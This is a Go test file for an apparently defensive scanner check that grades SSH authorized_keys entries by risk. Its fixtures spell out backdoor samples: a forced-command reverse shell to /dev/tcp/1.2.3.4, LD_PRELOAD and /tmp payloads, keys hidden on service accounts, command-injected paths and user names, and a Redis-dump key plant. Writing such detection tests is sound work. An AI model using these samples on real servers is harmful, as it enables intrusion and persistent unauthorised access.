package sshkeys

import (
	"encoding/base64"
	"os"
	"path"
	"strconv"
	"strings"
	"syscall"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

// Public keys generated with ssh-keygen; fingerprints from ssh-keygen -lf.
const (
	keyEd    = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICgDo06fMG0q+vUYhf94v0zf/7UDbmeS2F+VSb6wJ9I2 alice@laptop"
	fpEd     = "SHA256:UGXTQbCXf5zV4ALHm9dCFHQ00Y1RKTbKV8CWchZt78k"
	keyRSA   = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQClVQ5/l7XaaJkSKJWPAdiSrnwWhzUn+0dWPywSm/Nb3njnWyUyNeTE0q0PSf2Quw98/GtWHGbz7YPHjLspduDc8GourENjrVQ2P+27JCbgUSdIvu8HfdN2VSCqq2dsOMe31SV8q6mP2/QjlMlj4UYQ7rGPBbixNduNPVg0oeQtRdG85jLZ8tPJrr2ePJJyDctERBhwnnc4Ni3Jzuwkuzm9s3LcKHHomM3Wn/rtXZsQepRlV7dmUNVTIhJb3PZPCT2vzruJp789+IplF5JK2sSdswCeXGn1UT4DlEMGzlZhGoXoiHzFzhqsYPgWAyhcGHf90UClg64+l4d1Av300p4L deploy key"
	fpRSA    = "SHA256:n1j7cvrauAmcSIswJ16t/ERUl9JR4g+RNbn8W4d5+pM"
	keyECDSA = "ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBLZN8V7nMPuDvglRkZKwOGHbR3gXGBt/i22mZkqnsVIQpul1CxyZY6fxljz/nqJkyHeKNCTcPaq274mhiHbPdNo="
	fpECDSA  = "SHA256:CBO2QAHR9AqmTREKvYPTQ01SfyT6k0CPuyUKv4Gj0s0"
)

// Debian 12 default accounts plus a regular user and some service users.
const passwd = "root:x:0:0:root:/root:/bin/bash\n" +
	"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n" +
	"bin:x:2:2:bin:/bin:/usr/sbin/nologin\n" +
	"sys:x:3:3:sys:/dev:/usr/sbin/nologin\n" +
	"www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n" +
	"nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n" +
	"sshd:x:102:65534::/run/sshd:/usr/sbin/nologin\n" +
	"git:x:110:110:git:/var/lib/git:/bin/sh\n" +
	"news:x:9:9:news:/var/spool/news:/usr/sbin/nologin \n" +
	"rhnobody:x:65533:65533:Kernel Overflow User:/:/sbin/nologin\n" +
	"alice:x:1000:1000:Alice:/home/alice:/bin/bash\n" +
	"operator:x:11:0:operator:/root:/sbin/nologin\n" +
	"upload:x:1001:1001::/home/upload:/usr/sbin/nologin\n" +
	"ubuntu:x:1002:1002:Ubuntu:/home/ubuntu:/bin/bash\n" +
	"opc:x:1003:1003::/home/opc:/bin/bash\n"

func newFS(t *testing.T) *checktest.FS {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.Mkdir("/root").Mkdir("/home/alice").Mkdir("/var/www").Mkdir("/var/lib/git").Mkdir("/usr/sbin").Mkdir("/run/sshd").Mkdir("/home/upload")
	return fs
}

func TestCleanSystem(t *testing.T) {
	got := checktest.Run(t, Check{}, newFS(t).Context())
	if len(got) != 0 {
		t.Errorf("findings on a system without keys:\n%s", checktest.Dump(got))
	}
}

func TestParseLine(t *testing.T) {
	cases := []struct {
		line, typ, fp, comment, cmd string
		err                         bool
	}{
		{line: keyEd, typ: "ssh-ed25519", fp: fpEd, comment: "alice@laptop"},
		{line: keyRSA, typ: "ssh-rsa", fp: fpRSA, comment: "deploy key"},
		{line: keyECDSA, typ: "ecdsa-sha2-nistp256", fp: fpECDSA},
		{line: `command="echo 'Please login as the user \"ubuntu\" rather than the user \"root\".';echo;sleep 10;exit 142",no-port-forwarding ` + keyEd,
			typ: "ssh-ed25519", fp: fpEd, comment: "alice@laptop", cmd: `echo 'Please login as the user "ubuntu" rather than the user "root".';echo;sleep 10;exit 142`},
		{line: `from="10.0.0.0/8,192.168.1.1",no-pty ` + keyRSA, typ: "ssh-rsa", fp: fpRSA, comment: "deploy key"},
		{line: "ssh-ed25519 !!!notbase64", err: true},
		{line: "hello world", err: true},
		{line: `command="unterminated ` + keyEd, err: true},
		{line: "no-pty", err: true},
	}
	for _, c := range cases {
		k, err := ParseLine(c.line)
		if c.err {
			if err == nil {
				t.Errorf("%q: want error", c.line)
			}
			continue
		}
		if err != nil {
			t.Errorf("%q: %v", c.line, err)
			continue
		}
		if k.Type != c.typ || k.Fingerprint != c.fp || k.Comment != c.comment || k.Command != c.cmd {
			t.Errorf("%q: got %+v", c.line, k)
		}
	}
}

func TestCases(t *testing.T) {
	cases := []struct {
		name  string
		files map[string]string
		sshd  string
		sev   check.Severity
		about string
		title string // substring of the title
	}{
		{name: "root key", files: map[string]string{"/root/.ssh/authorized_keys": keyEd + "\n"},
			sev: check.Review, about: "/root/.ssh/authorized_keys:" + fpEd, title: "SSH key for root: ed25519 SHA256:UGXTQbCXf5z"},
		{name: "user key", files: map[string]string{"/home/alice/.ssh/authorized_keys": "# my keys\n\n" + keyRSA + "\n"},
			sev: check.Review, about: "/home/alice/.ssh/authorized_keys:" + fpRSA, title: "(deploy key)"},
		{name: "cloud root redirect is only info", files: map[string]string{"/root/.ssh/authorized_keys": `no-port-forwarding,no-agent-forwarding,no-X11-forwarding,command="echo 'Please login as the user \"ubuntu\" rather than the user \"root\".';echo;sleep 10;exit 142" ` + keyEd + "\n"},
			sev: check.Info, about: fpEd},
		{name: "cloud stub with extra environment", files: map[string]string{"/root/.ssh/authorized_keys": `environment="X=1",command="echo 'Please login as the user \"ubuntu\" rather than the user \"root\".';echo;sleep 10;exit 142" ` + keyEd + "\n"},
			sev: check.Review, about: fpEd},
		{name: "cloud stub look-alike with extra command", files: map[string]string{"/root/.ssh/authorized_keys": `command="echo 'Please login as the user \"ubuntu\" rather than the user \"root\".';/bin/bash;exit 142" ` + keyEd + "\n"},
			sev: check.Review, about: fpEd},
		{name: "authorized_keys2", files: map[string]string{"/home/alice/.ssh/authorized_keys2": keyEd + "\n"},
			sev: check.Review, about: "authorized_keys2:" + fpEd},
		{name: "www-data key", files: map[string]string{"/var/www/.ssh/authorized_keys": keyEd + "\n"},
			sev: check.Suspicious, about: "/var/www/.ssh/authorized_keys:" + fpEd, title: "SSH key for www-data"},
		// barman / pgBackRest log in as postgres (a system account with bash).
		{name: "system account with standard shell", files: map[string]string{"/var/lib/git/.ssh/authorized_keys": keyEd + "\n"},
			sev: check.Review, about: "/var/lib/git/.ssh/authorized_keys:"},
		// PANIX --backdoor-system-user: key for news (or nobody, whose home
		// /nonexistent is created) plus a shell "/usr/sbin/nologin ".
		{name: "system account with disguised shell", files: map[string]string{"/var/spool/news/.ssh/authorized_keys": keyEd + "\n"},
			sev: check.Suspicious, about: "/var/spool/news/.ssh/authorized_keys:"},
		{name: "nobody with /nonexistent home", files: map[string]string{"/nonexistent/.ssh/authorized_keys": keyEd + "\n"},
			sev: check.Suspicious, about: "/nonexistent/.ssh/authorized_keys:", title: "SSH key for nobody"},
		{name: "RHEL nobody with / home", files: map[string]string{"/.ssh/authorized_keys": keyEd + "\n"},
			sev: check.Suspicious, about: "/.ssh/authorized_keys:", title: "SSH key for rhnobody"},
		{name: "service forced shell is not a fixed command", files: map[string]string{"/var/www/.ssh/authorized_keys": `command="/bin/bash -i" ` + keyEd + "\n"},
			sev: check.Suspicious, about: "/var/www/.ssh/authorized_keys:"},
		{name: "service forced command with shell operators", files: map[string]string{"/var/www/.ssh/authorized_keys": `command="/usr/bin/rsync --server; sh" ` + keyEd + "\n"},
			sev: check.Suspicious, about: "/var/www/.ssh/authorized_keys:"},
		{name: "borg serve on service account", files: map[string]string{"/var/www/.ssh/authorized_keys": `command="borg serve --restrict-to-path /srv/backup",restrict ` + keyEd + "\n"},
			sev: check.Review, about: "/var/www/.ssh/authorized_keys:"},
		{name: "ssh rc", files: map[string]string{"/home/alice/.ssh/rc": "if read proto cookie && [ -n \"$DISPLAY\" ]; then echo add unix:${DISPLAY#*:} $proto $cookie | xauth -q -; fi\n"},
			sev: check.Review, about: "rc:/home/alice/.ssh/rc"},
		{name: "ssh rc payload", files: map[string]string{"/root/.ssh/rc": "/dev/shm/.k/agent >/dev/null 2>&1 &\n"},
			sev: check.Suspicious, about: "rc:/root/.ssh/rc"},
		{name: "ssh environment LD_PRELOAD", files: map[string]string{"/root/.ssh/environment": "LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libx.so\n"},
			sev: check.Suspicious, about: "environment:/root/.ssh/environment"},
		{name: "ssh environment PATH with PermitUserEnvironment", sshd: "PermitUserEnvironment yes\n", files: map[string]string{"/home/alice/.ssh/environment": "PATH=/usr/local/bin:/usr/bin:/bin\n"},
			sev: check.Review, about: "environment:/home/alice/.ssh/environment"},
		{name: "gitea forced command", files: map[string]string{"/var/lib/git/.ssh/authorized_keys": `command="/usr/local/bin/gitea --config=/etc/gitea/app.ini serv key-3",no-port-forwarding,no-X11-forwarding,no-agent-forwarding,no-pty,no-user-rc,restrict ` + keyEd + "\n"},
			sev: check.Review, about: "/var/lib/git/.ssh/authorized_keys:"},
		{name: "forced command in tmp", files: map[string]string{"/home/alice/.ssh/authorized_keys": `command="/tmp/.x/run" ` + keyEd + "\n"},
			sev: check.Suspicious, about: fpEd},
		{name: "forced command reverse shell", files: map[string]string{"/root/.ssh/authorized_keys": `command="bash -i >& /dev/tcp/1.2.3.4/4444 0>&1" ` + keyEd + "\n"},
			sev: check.Suspicious, about: fpEd},
		{name: "service forced tmp command", files: map[string]string{"/var/www/.ssh/authorized_keys": `command="/dev/shm/a" ` + keyEd + "\n"},
			sev: check.Suspicious, about: fpEd},
		{name: "environment LD_PRELOAD", files: map[string]string{"/root/.ssh/authorized_keys": `environment="LD_PRELOAD=/lib/x.so" ` + keyEd + "\n"},
			sev: check.Suspicious, about: fpEd},
		{name: "bad line", files: map[string]string{"/root/.ssh/authorized_keys": keyEd + "\nAAAAB3NzaC1yc2EAAAADAQABAAABAQClVQ5 wrapped\n"},
			sev: check.Review, about: "/root/.ssh/authorized_keys:line:"},
		{name: "orphan home", files: map[string]string{"/home/olduser/.ssh/authorized_keys": keyEd + "\n"},
			sev: check.Review, about: "/home/olduser/.ssh/authorized_keys:" + fpEd, title: "deleted account"},
		{name: "configured central file", sshd: "AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/keys/%u\n",
			files: map[string]string{"/etc/ssh/keys/alice": keyECDSA + "\n"}, sev: check.Review, about: "/etc/ssh/keys/alice:" + fpECDSA},
		{name: "configured central file for service", sshd: "AuthorizedKeysFile /etc/ssh/keys/%u\n",
			files: map[string]string{"/etc/ssh/keys/www-data": keyECDSA + "\n"}, sev: check.Suspicious, about: "/etc/ssh/keys/www-data:"},
		{name: "configured shared file", sshd: "AuthorizedKeysFile /etc/ssh/authorized_keys\n",
			files: map[string]string{"/etc/ssh/authorized_keys": keyRSA + "\n"}, sev: check.Review, about: "/etc/ssh/authorized_keys:", title: "any account"},
		{name: "configured hidden relative", sshd: "AuthorizedKeysFile .ssh/authorized_keys .cache/.k\n",
			files: map[string]string{"/home/alice/.cache/.k": keyRSA + "\n"}, sev: check.Suspicious, about: "/home/alice/.cache/.k:"},
		{name: "configured hidden dir", sshd: "AuthorizedKeysFile .ssh/authorized_keys .config/.k/keys\n",
			files: map[string]string{"/home/alice/.config/.k/keys": keyRSA + "\n"}, sev: check.Suspicious, about: "/home/alice/.config/.k/keys:"},
		{name: "configured temp location", sshd: "AuthorizedKeysFile .ssh/authorized_keys /var/tmp/.k/%u\n",
			files: map[string]string{"/var/tmp/.k/root": keyRSA + "\n"}, sev: check.Suspicious, about: "/var/tmp/.k/root:", title: "SSH key for root"},
		{name: "sftp-only user", sshd: "Subsystem sftp internal-sftp\nMatch Group sftponly\n  ChrootDirectory %h\n  ForceCommand internal-sftp\n",
			files: map[string]string{"/home/upload/.ssh/authorized_keys": keyEd + "\n"}, sev: check.Review, about: "/home/upload/.ssh/authorized_keys:"},
		{name: "nologin regular user without sftp setup", files: map[string]string{"/home/upload/.ssh/authorized_keys": keyEd + "\n"},
			sev: check.Suspicious, about: "/home/upload/.ssh/authorized_keys:"},
		{name: "shared root home with nologin operator", files: map[string]string{"/root/.ssh/authorized_keys": keyEd + "\n"},
			sev: check.Review, about: "/root/.ssh/authorized_keys:", title: "for root"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fs := newFS(t)
			if tc.sshd != "" {
				fs.File("/etc/ssh/sshd_config", tc.sshd, 0o644)
			}
			for p, c := range tc.files {
				fs.File(p, c, 0o600)
				if strings.Contains(p, "/.ssh/") {
					os.Chmod(fs.Host(p[:strings.Index(p, "/.ssh/")+5]), 0o700)
				}
			}
			got := checktest.Run(t, Check{}, fs.Context())
			f := checktest.Want(t, got, tc.sev, tc.about)
			if tc.title != "" && !strings.Contains(f.Title, tc.title) {
				t.Errorf("title %q does not contain %q", f.Title, tc.title)
			}
			if f.Verify == "" || f.Reason == "" || f.Benign == "" || f.Fingerprint == "" {
				t.Errorf("incomplete finding %+v", f)
			}
			for _, x := range got {
				if x.Severity > tc.sev {
					t.Errorf("unexpected higher finding: %s %s", x.Severity, x.Key)
				}
			}
		})
	}
}

func TestAuthorizedKeys2Reason(t *testing.T) {
	fs := newFS(t)
	fs.File("/home/alice/.ssh/authorized_keys2", keyEd+"\n", 0o600)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "authorized_keys2")
	if !strings.Contains(f.Reason, "authorized_keys2") {
		t.Errorf("reason does not mention authorized_keys2: %s", f.Reason)
	}
}

func TestPermissions(t *testing.T) {
	fs := newFS(t)
	fs.File("/home/alice/.ssh/authorized_keys", keyEd+"\n", 0o666)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "perm:/home/alice/.ssh/authorized_keys")

	fs = newFS(t)
	fs.File("/home/alice/.ssh/authorized_keys", keyEd+"\n", 0o600)
	os.Chmod(fs.Host("/home/alice/.ssh"), 0o777)
	got = checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "perm:/home/alice/.ssh/authorized_keys")
	if !strings.Contains(f.Reason, "/home/alice/.ssh is writable") {
		t.Errorf("reason: %s", f.Reason)
	}
}

func TestFingerprintChangesWithOptions(t *testing.T) {
	run := func(line string) check.Finding {
		fs := newFS(t)
		fs.File("/root/.ssh/authorized_keys", line+"\n", 0o600)
		return checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), check.Review, fpEd)
	}
	a, b := run(keyEd), run(`no-pty `+keyEd)
	if a.ID != b.ID {
		t.Error("ID changed with options")
	}
	if a.Fingerprint == b.Fingerprint {
		t.Error("fingerprint did not change with options")
	}
}

func TestDuplicateKeyListedOnce(t *testing.T) {
	fs := newFS(t)
	fs.File("/root/.ssh/authorized_keys", keyEd+"\n"+keyEd+"\n", 0o600)
	got := checktest.Run(t, Check{}, fs.Context())
	if n := len(checktest.Find(got, fpEd)); n != 1 {
		t.Errorf("got %d findings", n)
	}
}

func TestFIFOIgnored(t *testing.T) {
	fs := newFS(t)
	fs.Mkdir("/root/.ssh")
	if err := mkfifo(fs.Host("/root/.ssh/authorized_keys")); err != nil {
		t.Skip(err)
	}
	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	checktest.None(t, got, check.Suspicious)
}

func mkfifo(p string) error { return syscall.Mkfifo(p, 0o600) }

// TestPlainEnvironmentIgnored: without PermitUserEnvironment sshd does not
// read ~/.ssh/environment, so a harmless one is not reported.
func TestPlainEnvironmentIgnored(t *testing.T) {
	fs := newFS(t)
	fs.File("/home/alice/.ssh/environment", "PATH=/usr/bin:/bin\n", 0o600)
	got := checktest.Run(t, Check{}, fs.Context())
	if len(got) != 0 {
		t.Errorf("unexpected findings:\n%s", checktest.Dump(got))
	}
}

// TestTooLarge: sshd reads key files of any size, so padding must not hide
// a key.
func TestTooLarge(t *testing.T) {
	fs := newFS(t)
	pad := strings.Repeat("# padding padding padding padding padding padding\n", int(maxFileBytes/50)+10)
	fs.File("/root/.ssh/authorized_keys", pad+keyEd+"\n", 0o600)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "too-large:/root/.ssh/authorized_keys")
}

// TestManyKeysKeepsSuspicious: keys beyond the listing limit that are
// graded higher than Review are still reported.
func TestManyKeysKeepsSuspicious(t *testing.T) {
	var b strings.Builder
	for i := 0; i < maxKeys+5; i++ {
		// Distinct valid blobs: a fake key type prefix plus a counter.
		blob := base64.StdEncoding.EncodeToString([]byte("\x00\x00\x00\x0bssh-ed25519" + strconv.Itoa(i)))
		b.WriteString("ssh-ed25519 " + blob + " k" + strconv.Itoa(i) + "\n")
	}
	b.WriteString(`command="/tmp/x" ` + keyEd + "\n")
	fs := newFS(t)
	fs.File("/root/.ssh/authorized_keys", b.String(), 0o600)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, fpEd)
	checktest.Want(t, got, check.Review, "too-many:/root/.ssh/authorized_keys")
	if len(got) > maxKeys+3 {
		t.Errorf("%d findings", len(got))
	}
}

// TestVerifyQuoting: a home directory chosen by an intruder must not run
// as a command when a person pastes the Verify line.
func TestVerifyQuoting(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nx:x:1000:1000::/home/a;id:/bin/bash\n", 0o644)
	fs.File("/home/a;id/.ssh/authorized_keys", keyEd+"\n", 0o600)
	os.Chmod(fs.Host("/home/a;id/.ssh"), 0o700)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, fpEd)
	if !strings.Contains(f.Verify, "'/home/a;id/.ssh/authorized_keys'") {
		t.Errorf("verify not quoted: %s", f.Verify)
	}
}

// TestCommentControlCharacters: escape sequences in a key comment must not
// reach the terminal.
func TestCommentControlCharacters(t *testing.T) {
	fs := newFS(t)
	fs.File("/root/.ssh/authorized_keys", keyEd+" \x1b]0;owned\x07\x1b[2Jx\n", 0o600)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, fpEd)
	if strings.ContainsAny(f.Title+f.Evidence["comment"], "\x1b\x07") {
		t.Errorf("control characters in %q", f.Title)
	}
}

func FuzzParseLine(f *testing.F) {
	for _, s := range []string{keyEd, keyRSA, keyECDSA, `command="a \"b\" c",no-pty,environment="X=1" ` + keyEd, `from="1.2.3.4" ssh-rsa AAAA`, `"` + keyEd} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, line string) {
		k, err := ParseLine(line)
		if err == nil && !strings.HasPrefix(k.Fingerprint, "SHA256:") {
			t.Fatalf("bad fingerprint %q", k.Fingerprint)
		}
		fixedCommand(line)
	})
}

// TestSymlinkToTemp: authorized_keys linked to a file in a temporary
// directory lets anyone who can write there add keys.
func TestSymlinkToTemp(t *testing.T) {
	fs := newFS(t)
	fs.File("/var/tmp/.k", keyEd+"\n", 0o644)
	fs.Symlink("/var/tmp/.k", "/home/alice/.ssh/authorized_keys")
	os.Chmod(fs.Host("/home/alice/.ssh"), 0o700)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Suspicious, "/home/alice/.ssh/authorized_keys:"+fpEd)
	if f.Evidence["link_target"] != "/var/tmp/.k" {
		t.Errorf("evidence %v", f.Evidence)
	}
	// A link to a normal place stays Review.
	fs = newFS(t)
	fs.File("/etc/ssh/keys/alice", keyEd+"\n", 0o644)
	fs.Symlink("/etc/ssh/keys/alice", "/home/alice/.ssh/authorized_keys")
	got = checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "/home/alice/.ssh/authorized_keys:"+fpEd)
}

// TestSameKeyOtherOptions: a key listed first with a harmless forced
// command and again without restrictions must show both lines.
func TestSameKeyOtherOptions(t *testing.T) {
	fs := newFS(t)
	fs.File("/root/.ssh/authorized_keys", `from="10.9.9.9",command="/bin/true" `+keyEd+"\n"+`command="/tmp/.x" `+keyEd+"\n", 0o600)
	got := checktest.Run(t, Check{}, fs.Context())
	if n := len(checktest.Find(got, fpEd)); n != 2 {
		t.Fatalf("want 2 findings, got:\n%s", checktest.Dump(got))
	}
	checktest.Want(t, got, check.Suspicious, fpEd)
}

// cloudInitStub builds a key line the way cloud-init writes it for the
// account it turns away: its disable_root_opts with $USER and
// $DISABLE_USER filled in. opts replaces the leading option list when
// not "-".
func cloudInitStub(user, disabled, opts string) string {
	const disableRootOpts = `no-port-forwarding,no-agent-forwarding,no-X11-forwarding,command="echo 'Please login as the user \"$USER\" rather than the user \"$DISABLE_USER\".';echo;sleep 10;exit 142"`
	o := disableRootOpts
	if opts != "-" {
		o = strings.Replace(o, "no-port-forwarding,no-agent-forwarding,no-X11-forwarding,", opts, 1)
	}
	return strings.NewReplacer("$USER", user, "$DISABLE_USER", disabled).Replace(o) + " " + keyEd + "\n"
}

// Oracle Cloud Ubuntu images turn opc away with cloud-init's stub; root's
// stub stays Info too. Look-alikes and stubs that still allow tunnels are
// reported.
func TestCloudInitStub(t *testing.T) {
	cases := []struct {
		name, file, line string
		sev              check.Severity
		reason           string // substring of the reason
		notReason        string
	}{
		{"opc stub", "/home/opc/.ssh/authorized_keys", cloudInitStub("ubuntu", "opc", "-"), check.Info, `rather than the user opc"`, ""},
		{"root stub", "/root/.ssh/authorized_keys", cloudInitStub("ubuntu", "root", "-"), check.Info, `rather than the user root"`, ""},
		{"stub with restrict", "/home/opc/.ssh/authorized_keys", cloudInitStub("ubuntu", "opc", "restrict,"), check.Info, "cannot be used", ""},
		{"stub without no-port-forwarding", "/home/opc/.ssh/authorized_keys", cloudInitStub("ubuntu", "opc", ""), check.Review, "open tunnels", "starts a shell"},
		{"stub with permitopen", "/home/opc/.ssh/authorized_keys", cloudInitStub("ubuntu", "opc", `no-port-forwarding,permitopen="*:*",`), check.Review, "open tunnels", ""},
		{"stub with port-forwarding after restrict", "/home/opc/.ssh/authorized_keys", cloudInitStub("ubuntu", "opc", "restrict,port-forwarding,"), check.Review, "open tunnels", ""},
		{"stub with environment", "/home/opc/.ssh/authorized_keys", cloudInitStub("ubuntu", "opc", `environment="X=1",no-port-forwarding,`), check.Review, "", "cannot be used"},
		{"stub with cert-authority", "/home/opc/.ssh/authorized_keys", cloudInitStub("ubuntu", "opc", `cert-authority,no-port-forwarding,`), check.Review, "certificate authority", "cannot be used"},
		{"different forced command", "/home/opc/.ssh/authorized_keys", `no-port-forwarding,command="echo hi;/bin/bash" ` + keyEd + "\n", check.Review, "starts a shell or chains", "cannot be used"},
		{"injection in the user name", "/home/opc/.ssh/authorized_keys", cloudInitStub("ubuntu", `opc\".';bash;echo '\"x`, "-"), check.Review, "", "cannot be used"},
		{"extra command after the stub", "/home/opc/.ssh/authorized_keys", strings.Replace(cloudInitStub("ubuntu", "opc", "-"), "exit 142", "exit 142;bash", 1), check.Review, "", "cannot be used"},
		{"stub on a service account", "/var/www/.ssh/authorized_keys", cloudInitStub("ubuntu", "www-data", ""), check.Suspicious, "open tunnels", ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fs := newFS(t)
			fs.File(tc.file, tc.line, 0o600)
			os.Chmod(fs.Host(path.Dir(tc.file)), 0o700)
			got := checktest.Run(t, Check{}, fs.Context())
			f := checktest.Want(t, got, tc.sev, tc.file+":"+fpEd)
			if !strings.Contains(f.Reason, tc.reason) || (tc.notReason != "" && strings.Contains(f.Reason, tc.notReason)) {
				t.Errorf("reason %q", f.Reason)
			}
			if len(got) != 1 {
				t.Errorf("want one finding:\n%s", checktest.Dump(got))
			}
		})
	}
}

// A Redis database dump saved as root's authorized_keys (the usual way in
// through a Redis server without a password): binary data with the
// attacker's key between newlines. sshd accepts that key; the check must
// list it, and no byte of the binary parts may reach a title or evidence.
func TestRedisDumpAsAuthorizedKeys(t *testing.T) {
	dump := "REDIS0011\xfa\x09redis-ver\x067.0.15\xfa\x0aredis-bits\xc0\x40\xfe\x00\xfb\x01\x00\x00\x01k\x40\x62" +
		"\n\n" + keyEd + "\n\n" +
		"\x00\x1b[2J\x9b junk\n\xff\x24\x7f\xd4\x87\x29\x0d\xe1\x28"
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.File("/root/.ssh/authorized_keys", dump, 0o600)
	got := checktest.Run(t, Check{}, fs.Context())
	if len(checktest.Find(got, fpEd)) == 0 {
		t.Errorf("the key inside the dump is not listed; got:\n%s", checktest.Dump(got))
	}
	if len(got) < 3 {
		t.Errorf("want the binary lines reported as unreadable; got:\n%s", checktest.Dump(got))
	}
	for _, f := range got {
		shown := []string{f.Title, f.Reason, f.Verify, f.Benign}
		for _, v := range f.Evidence {
			shown = append(shown, v)
		}
		for _, s := range shown {
			for _, c := range s {
				if c < 0x20 || c == 0x7f || (c >= 0x80 && c < 0xa0) {
					t.Errorf("control character %U in %q (finding %s)", c, s, f.Key)
				}
			}
		}
	}
}
